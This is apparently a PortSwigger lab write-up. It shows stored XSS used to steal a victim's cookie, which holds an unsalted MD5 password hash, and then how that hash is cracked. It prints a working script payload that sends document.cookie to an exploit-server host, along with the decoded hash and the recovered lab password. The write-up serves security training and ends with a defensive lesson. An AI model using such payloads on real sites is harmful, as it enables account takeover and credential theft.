# Lab 10: Offline password cracking

**Difficulty:** Practitioner
**Status:** Solved
**Credentials found:** `carlos:onceuponatime`

## Concept

This lab chains two separate bugs together: a stored XSS vulnerability (to steal a victim's cookie) and a weak cookie-hashing scheme (to turn that stolen cookie into a plaintext password). The app stores the user's password hash inside the `stay-logged-in` cookie, in the same `base64("username:md5(password)")` format seen in Lab 9. On its own that's only exploitable if you can guess the password — but here, the comment functionality on blog posts is vulnerable to stored XSS, which means an attacker can steal *someone else's* cookie (and therefore their hash) without ever touching their real session or password.

## Finding

The `website` field on the comment form looked promising at first — it accepted a URL-shaped payload like `http://foo"><svg onload=alert(1)>` and returned a `302` instead of the "Invalid website." validation error a bare payload got. But inspecting the live DOM via DevTools showed the entire string sitting inside a single `href` attribute as one cohesive value — the quote character was properly HTML-entity-encoded server-side, so no breakout actually occurred. That field was a dead end.

The actual vulnerable field is the **comment text** itself, which accepts a raw `<script>` tag with no sanitization at all.

## Exploitation

1. Noted the exploit server domain for this lab instance.
2. Posted a new comment on any blog post with the comment body set to:
   ```
   <script>document.location='https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/log?c='+document.cookie</script>
   ```
3. Waited for PortSwigger's simulated victim (Carlos) to visit the blog post in the background — no manual "deliver to victim" step was needed since the victim bot crawls posts automatically.
4. Checked the exploit server's **Access Log** and found a request from a different IP/user-agent ("Victim") containing `stay-logged-in=Y2FybG9zOjI2MzIzYzE2ZDVmNGRhYmZmM2JiMTM2ZjI0NjBhOTQz`.
5. Base64-decoded that value to get `carlos:26323c16d5f4dabff3bb136f2460a943` — Carlos's MD5 password hash, not his password.
6. Cracked the hash offline (no server interaction at all): the official approach for this lab is to paste the hash into a search engine, since MD5 is fast and unsalted enough that common passwords' hashes are often already publicly indexed. This revealed the password `onceuponatime`, independently verified locally with `md5sum`.
7. Logged in as `carlos:onceuponatime`, went to "My account", and deleted the account — solving the lab.

## General lesson

Storing a password *hash* client-side (in a cookie) is not a safe alternative to storing the password itself if the hash is fast and unsalted — MD5 can be brute-forced or looked up trivially once obtained. The real severity here comes from chaining: XSS turns "the victim would have to give me their cookie" into "I can take it without their knowledge or involvement," and a weak cookie-hashing scheme turns "I have their cookie" into "I have their actual password." Neither bug alone is as dangerous as the two combined — a reminder that stored XSS anywhere on a site should be treated as a path to full account compromise, not just cosmetic script execution, once any sensitive value becomes readable via `document.cookie`.

---

[All authentication labs](./README.md) · [← Lab 9](./lab-09.md)
